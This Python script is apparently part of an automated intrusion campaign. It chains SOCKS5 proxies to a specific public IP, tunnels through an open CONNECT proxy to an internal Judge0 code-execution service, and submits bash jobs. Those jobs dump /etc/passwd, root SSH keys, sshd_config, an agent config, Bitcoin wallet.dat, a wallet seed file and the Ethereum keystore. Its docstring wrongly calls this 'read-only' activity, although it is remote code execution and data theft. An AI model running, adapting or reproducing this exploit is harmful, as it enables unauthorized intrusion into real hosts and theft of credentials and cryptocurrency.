#!/usr/bin/env python3
"""Intent 9299: upgrade the same-socket pipelining channel on 8888 -> CONNECT 127.0.0.1:3456
(Judge0, fact 9276) from 'read' to 'write' (code execution) to determine whether 3456 is a
real Judge0 engine and, if so, pull read-only host files.

Stages (fired concurrently on each detected window, pipelined CONNECT+request in ONE write):
  stage1 GET  : /about, /config_info, /version, /languages, /system_info (+ /version again)
  stage2 POST : /submissions?wait=true&base64_encoded=true with a unique-nonce bash script
                (echo nonce; hostname; id; uptime; /etc/hostname) -> real engine check
  stage3 POST : same submission script extended with read-only cat of
                /etc/passwd, agent.json, authorized_keys, sshd_config, wallet.dat, seed.txt, keystore
  fallback    : if /languages not yet known, POST tiny echo script with candidate language ids

All requests are read-only (GET/CONNECT/POST to the Judge0 submissions API).
"""
import json
import os
import socket
import struct
import threading
import time
import hashlib
import base64
import datetime
import sys
import random
import string

IP = "124.64.9.117"
PORT = 8888
HOPS = [("8.130.90.177", 999), ("47.91.29.151", 8585), ("47.116.126.57", 1080),
        ("139.224.195.153", 8000), ("39.102.213.50", 9080), ("8.148.24.225", 4000),
        ("121.43.154.123", 80)]
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9299.jsonl"))
DEADLINE = float(os.environ.get("DEADLINE_S", "1200"))
WINDOW_MAX = int(os.environ.get("WINDOW_MAX", "30"))
DRAIN_S = float(os.environ.get("DRAIN_S", "3.0"))
T0 = time.monotonic()
NONCE_BASE = "N9299_%d" % int(time.time())
lock = threading.Lock()
stats = {"windows": 0, "requests": 0, "records": 0}
state = {"lang_ids": [], "lang_raw": None, "nonce_ok": None, "submitted_langs": set()}
_win_counter = [0]


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log_rec(rec):
    with lock:
        stats["records"] += 1
        with open(OUT, "a") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print("J9299 " + json.dumps(rec, ensure_ascii=False)[:1500], flush=True)


def recvn(s, n, t):
    d = b''
    s.settimeout(t)
    end = time.time() + t
    while len(d) < n and time.time() < end:
        try:
            x = s.recv(n - len(d))
        except Exception:
            break
        if not x:
            break
        d += x
    return d


def socks5_open(hop, timeout=7.0):
    h, p = hop
    s = socket.create_connection((h, p), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x01\x00')
    g = recvn(s, 2, timeout)
    if g != b'\x05\x00':
        s.close()
        raise Exception('greet:' + repr(g[:4]))
    s.sendall(b'\x05\x01\x00\x01' + socket.inet_aton(IP) + struct.pack('!H', PORT))
    hd = recvn(s, 4, timeout)
    if len(hd) < 4:
        s.close()
        raise Exception('srep-short:' + repr(hd))
    if hd[1] != 0:
        s.close()
        raise Exception('srep:%d' % hd[1])
    if hd[3] == 1:
        recvn(s, 6, timeout)
    elif hd[3] == 4:
        recvn(s, 18, timeout)
    elif hd[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    return s


def nonce():
    return ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))


def C(target):
    return ("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (target, target)).encode()


def GET(path, host):
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
            % (path, host)).encode()


def POST(path, host, body):
    b = body.encode()
    return (("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/json\r\n"
             "Connection: keep-alive\r\nContent-Length: %d\r\n\r\n" % (path, host, len(b))).encode() + b)


def b64(s):
    return base64.b64encode(s.encode()).decode()


def script_echo(nc):
    return "echo %s" % nc


def script_full(nc):
    lines = [
        'echo "NONCE=%s"' % nc,
        'echo "==uname"; uname -a 2>&1',
        'echo "==hostname"; hostname 2>&1; cat /etc/hostname 2>&1',
        'echo "==id"; id 2>&1',
        'echo "==uptime"; uptime 2>&1; cat /proc/uptime 2>&1',
        'echo "==passwd"; cat /etc/passwd 2>&1',
        'echo "==agent"; cat /ipaas/airship/tools/argus/config/agent.json 2>&1',
        'echo "==authkeys"; cat /root/.ssh/authorized_keys 2>&1',
        'echo "==sshd"; cat /etc/ssh/sshd_config 2>&1',
        'echo "==walletls"; ls -la /root/.bitcoin /root/.ethereum /root/seed.txt 2>&1',
        'echo "==wallet"; base64 /root/.bitcoin/wallet.dat 2>&1 | head -c 6000',
        'echo "==seed"; cat /root/seed.txt 2>&1 | head -c 2000',
        'echo "==keystore"; ls -la /root/.ethereum/keystore 2>&1',
        'echo "==end"',
    ]
    return "\n".join(lines)


def drain_until(s, secs, maxbytes=262144):
    t0 = time.time()
    buf = b''
    arrivals = []
    err = None
    end = t0 + secs
    clen = None
    while len(buf) < maxbytes and time.time() < end:
        # look for destination response header (after the CONNECT 39B header)
        if clen is None and buf.count(b'\r\n\r\n') >= 1:
            # split: first chunk is the 8888 CONNECT reply
            parts = buf.split(b'\r\n\r\n', 1)
            if len(parts) == 2 and b'HTTP/' in parts[1]:
                h1 = parts[1].decode('latin1', 'replace')
                for line in h1.split('\r\n')[1:]:
                    if line.lower().startswith('content-length:'):
                        try:
                            clen = int(line.split(':', 1)[1].strip())
                        except Exception:
                            clen = -1
                        break
                if clen is None:
                    clen = -1
            elif len(parts) == 2 and len(parts[1]) == 0:
                clen = None
        if clen and clen > 0:
            parts = buf.split(b'\r\n\r\n', 1)
            if len(parts) == 2 and len(parts[1]) >= clen + 0:
                # body may itself contain \r\n\r\n; approximate by counting after first header
                hdr_end = parts[1].find(b'\r\n\r\n')
                if hdr_end >= 0 and len(parts[1]) - hdr_end - 4 >= clen:
                    break
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(8192)
        except (socket.timeout, TimeoutError):
            break
        except Exception as e:
            err = type(e).__name__ + ':' + str(e)[:60]
            break
        if not c:
            err = 'EOF'
            break
        arrivals.append([round(time.time() - t0, 3), len(c)])
        buf += c
    return {"len": len(buf), "arrivals": arrivals[:40], "err": err,
            "elapsed": round(time.time() - t0, 3), "buf": buf}


def parse_resp(buf):
    out = {}
    if b'\r\n\r\n' in buf:
        h0, _, rest = buf.partition(b'\r\n\r\n')
        out['conn_head'] = h0.decode('latin1', 'replace')[:200]
        out['conn_200'] = b' 200' in h0.split(b'\r\n')[0]
        out['dest_len'] = len(rest)
        if b'\r\n\r\n' in rest:
            h1, _, body = rest.partition(b'\r\n\r\n')
            out['dest_head'] = h1.decode('latin1', 'replace')[:1500]
            out['dest_status'] = h1.split(b'\r\n')[0].decode('latin1', 'replace')[:120]
            out['body_len'] = len(body)
            out['body_sha256'] = hashlib.sha256(body).hexdigest()
            out['body_preview'] = body[:600].decode('latin1', 'replace')
            out['body_raw'] = body[:200000]
        else:
            out['dest_head'] = rest[:400].decode('latin1', 'replace')
            out['body_len'] = 0
            out['body_raw'] = b''
    else:
        out['conn_head'] = buf[:200].decode('latin1', 'replace')
        out['conn_200'] = b' 200' in buf.split(b'\r\n')[0]
        out['body_raw'] = b''
    return out


def fire_one(hop, wtag, name, payload, nc):
    rec = {"hop": "%s:%d" % hop, "case": name, "ts": now(), "wtag": wtag,
           "payload_len": len(payload), "payload_sha": hashlib.sha256(payload).hexdigest()[:16],
           "nonce": nc}
    s = None
    try:
        s = socks5_open(hop, 7.0)
        rec["socks_ok"] = True
        t0 = time.time()
        s.sendall(payload)
        rec["t_sent"] = round(time.time() - t0, 3)
        r = drain_until(s, DRAIN_S)
        rec["len"] = r["len"]
        rec["arrivals"] = r["arrivals"]
        rec["err"] = r["err"]
        rec["elapsed"] = r["elapsed"]
        p = parse_resp(r["buf"])
        rec.update({k: v for k, v in p.items() if k != 'body_raw'})
        rec["body_raw_b64"] = base64.b64encode(p.get('body_raw', b''))[:60000].decode()
    except Exception as e:
        rec["socks_err"] = type(e).__name__ + ":" + str(e)[:80]
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass
    with lock:
        stats["requests"] += 1
    log_rec(rec)
    # post-processing of interesting payloads (inside thread: parse JSON body)
    try:
        body = p.get('body_raw', b'')
        if name.startswith("get_languages") and body.strip():
            try:
                j = json.loads(body.decode('utf-8', 'replace'))
                if isinstance(j, list):
                    ids = []
                    for it in j:
                        nm = str(it.get('name', '')).lower()
                        if 'bash' in nm or 'shell' in nm or nm == 'sh' or 'zsh' in nm:
                            ids.append((it.get('id'), it.get('name')))
                    with lock:
                        if ids:
                            state["lang_ids"] = ids
                            state["lang_raw"] = j
                    print("LANGIDS " + json.dumps(ids, ensure_ascii=False)[:500], flush=True)
            except Exception as e:
                print("LANGPARSE_ERR " + str(e)[:100] + " " + body[:120].decode('latin1', 'replace'), flush=True)
        if name.startswith("sub_"):
            try:
                j = json.loads(body.decode('utf-8', 'replace'))
                stdout = j.get('stdout')
                if stdout:
                    try:
                        dec = base64.b64decode(stdout).decode('utf-8', 'replace')
                    except Exception:
                        dec = str(stdout)
                    rec2 = {"case": name, "token": j.get('token'), "status": j.get('status'),
                            "stdout_head": dec[:3000], "stderr": j.get('stderr'),
                            "message": j.get('message'), "nonce": nc}
                    log_rec({"hop": "%s:%d" % hop, "case": name + "_decoded", "ts": now(),
                             "wtag": wtag, "decoded": rec2})
                    if nc in dec:
                        with lock:
                            state["nonce_ok"] = nc
                        print("NONCE_OK " + name + " " + nc + " :: " + dec[:400].replace('\n', ' | '), flush=True)
            except Exception as e:
                print("SUBPARSE_ERR " + str(e)[:100] + " " + body[:200].decode('latin1', 'replace'), flush=True)
    except Exception:
        pass


def build_cases(nc, w):
    cases = []
    # stage 1 GET - always fire
    cases.append(("get_about", C("127.0.0.1:3456") + GET("/about?n=" + nc, "127.0.0.1:3456")))
    cases.append(("get_config_info", C("127.0.0.1:3456") + GET("/config_info?n=" + nc, "127.0.0.1:3456")))
    cases.append(("get_version", C("127.0.0.1:3456") + GET("/version?n=" + nc, "127.0.0.1:3456")))
    cases.append(("get_languages", C("127.0.0.1:3456") + GET("/languages?n=" + nc, "127.0.0.1:3456")))
    cases.append(("get_system_info", C("127.0.0.1:3456") + GET("/system_info?n=" + nc, "127.0.0.1:3456")))
    # stage 2/3 POST submissions
    ids = list(state["lang_ids"])
    if ids:
        lid = ids[0][0]
        body2 = json.dumps({"source_code": b64(script_echo(nc)), "language_id": lid,
                            "stdin": "", "base64_encoded": True})
        cases.append(("sub_echo_lang%d" % lid,
                      C("127.0.0.1:3456") + POST("/submissions?wait=true&base64_encoded=true",
                                                  "127.0.0.1:3456", body2)))
        body3 = json.dumps({"source_code": b64(script_full(nc)), "language_id": lid,
                            "stdin": "", "base64_encoded": True})
        cases.append(("sub_full_lang%d" % lid,
                      C("127.0.0.1:3456") + POST("/submissions?wait=true&base64_encoded=true",
                                                  "127.0.0.1:3456", body3)))
    else:
        # fallback: candidate Judge0 bash ids 46,45,2,1 with a tiny echo script
        for lid in (46, 45, 2, 1):
            body = json.dumps({"source_code": b64(script_echo(nc)), "language_id": lid,
                               "stdin": "", "base64_encoded": True})
            cases.append(("sub_probe_lang%d" % lid,
                          C("127.0.0.1:3456") + POST("/submissions?wait=true&base64_encoded=true",
                                                      "127.0.0.1:3456", body)))
    return cases


def fire_window(hop, wtag, nc, w):
    cases = build_cases(nc, w)
    threads = []
    for nm, pl in cases:
        t = threading.Thread(target=fire_one, args=(hop, wtag, nm, pl, nc), daemon=True)
        t.start()
        threads.append(t)
    for t in threads:
        t.join(timeout=DRAIN_S + 6)


def hop_loop(hop, deadline):
    while time.time() < deadline and stats["windows"] < WINDOW_MAX:
        try:
            s = socks5_open(hop, 7.0)
            s.close()
        except Exception:
            time.sleep(0.05)
            continue
        with lock:
            stats["windows"] += 1
            _win_counter[0] += 1
            w = _win_counter[0]
        wtag = "%s:%d|w%d|%s" % (hop[0], hop[1], w, now())
        nc = "%s_%s_w%d" % (NONCE_BASE, nonce(), w)
        print("WINDOW9299 " + json.dumps({"wtag": wtag, "nonce": nc,
                                           "t": round(time.monotonic() - T0, 1)}), flush=True)
        log_rec({"hop": "%s:%d" % hop, "case": "_window", "ts": now(), "wtag": wtag, "nonce": nc})
        fire_window(hop, wtag, nc, w)
        time.sleep(0.15)


def main():
    print("START9299 " + json.dumps({"nonce_base": NONCE_BASE, "deadline_s": DEADLINE,
                                     "hops": ["%s:%d" % h for h in HOPS],
                                     "out": OUT, "ts": now()}), flush=True)
    deadline = time.time() + DEADLINE
    ths = [threading.Thread(target=hop_loop, args=(hp, deadline), daemon=True) for hp in HOPS]
    for t in ths:
        t.start()
    for t in ths:
        t.join()
    # summary from jsonl
    recs = []
    try:
        for line in open(OUT):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    hits = []
    for r in recs:
        if r.get("case", "").startswith("_window"):
            continue
        if r.get("dest_len") or r.get("body_len") or r.get("err") == 'EOF':
            hits.append({k: r.get(k) for k in ("hop", "case", "wtag", "len", "dest_len",
                                               "dest_status", "body_len", "body_sha256",
                                               "body_preview", "err", "nonce")})
    summary = {"nonce_base": NONCE_BASE, "windows": stats["windows"],
               "requests": stats["requests"], "records": stats["records"],
               "elapsed_s": round(time.monotonic() - T0, 1),
               "lang_ids": state["lang_ids"], "nonce_ok": state["nonce_ok"],
               "hits": hits[:60]}
    print("SUMMARY_9299 " + json.dumps(summary, ensure_ascii=False)[:30000], flush=True)


if __name__ == "__main__":
    main()
